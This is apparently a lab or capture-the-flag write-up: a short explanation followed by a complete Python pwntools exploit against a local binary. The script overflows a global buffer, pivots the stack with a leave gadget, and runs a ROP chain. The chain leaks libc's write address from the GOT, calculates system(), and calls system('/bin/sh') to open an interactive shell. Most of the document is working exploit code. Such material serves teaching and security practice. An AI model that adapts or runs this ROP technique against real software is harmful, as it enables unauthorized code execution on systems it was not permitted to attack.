## Description
So our payload is stored in a global buffer. We utilize a leave gadget to pivot the stack into the global buffer, and we can then follow our rop chain inside this artificial stack. First we use `write` to leak the got address of libc write. Our exploit script can calculate the address of system using the known offset, then inject it back into the program over stdin (we have the next gadget read the system address into the stack so we can return to it next). We could chain this read multiple times to get the /bin/sh string from libc, but it's easier to just write /bin/sh into the buffer and since we know the address it will be at, we can just hardcode the pointer to /bin/sh for the argument to system. 
## Exploit

```python
#!/usr/bin/env python3

from pwn import * 
import os, sys

DEBUG = '-d' in sys.argv
BIN = '/home/lab06/upto-retaddr/target'
SCRIPT = """
init-pwndbg
b main
c
b start
b *start+158
c

"""

elf = ELF(BIN)

gbuf = 0x804c060
# 0x08049142: add esp, 0x10; leave; ret;
leave = 0x8049142
payload = b''
got_write = 0x804c018
"""
0x08049289: pop ebp; ret;
0x0804901e: pop ebx; ret;
0x08049284: pop edi; pop esi; pop ebx; ret;
0x08049285: pop esi; pop ebx; ret;
"""
pop3_ret = 0x8049284
pop_ret = 0x804901e

payload += b'A' * (272-len(payload))
payload += p32(gbuf+0x4000) # ebp 1 
payload += p32(leave)

payload += b'B' * (0x4000 - len(payload))
payload += p32(0xdeadbeef) # ebp 2

# gadget 1: leak address of libc write from GOT entry
payload += p32(elf.plt.write)
payload += p32(pop3_ret)
payload += p32(1) # STDOUT 
payload += p32(elf.got.write) # 
payload += p32(4)

# gadget 2: read the address of system into the stack, and return there next
payload += p32(elf.plt.read)
payload += p32(pop3_ret)
payload += p32(0) # STDIN
payload += p32(gbuf+len(payload)+8) # 
payload += p32(4)

payload += p32(0xcafebabe) # this will be overwritten with system 
payload += p32(pop_ret)
payload += p32(gbuf+len(payload)+4*4) # /bin/sh string pointer

payload += p32(elf.plt.exit)
payload += p32(0xdeadbeef)
payload += p32(0)

payload += b'/bin/sh\x00'


# this moves to our stack inside the gbuf, which we control 
#payload += p32(0xdeadbeef)

argv = [BIN]
env = {}

if DEBUG: 
    io = gdb.debug(argv, env=env, gdbscript=SCRIPT)
else: 
    io = process(argv, env=env)

print(io.readline())
io.send(payload)
leak = u32(io.recv(4))
system = leak - 0xc7730 
print('leaked write(): ', hex(leak))
print('calculated system(): ', hex(system))
io.write(p32(system))
print('sent system')
io.interactive()

```
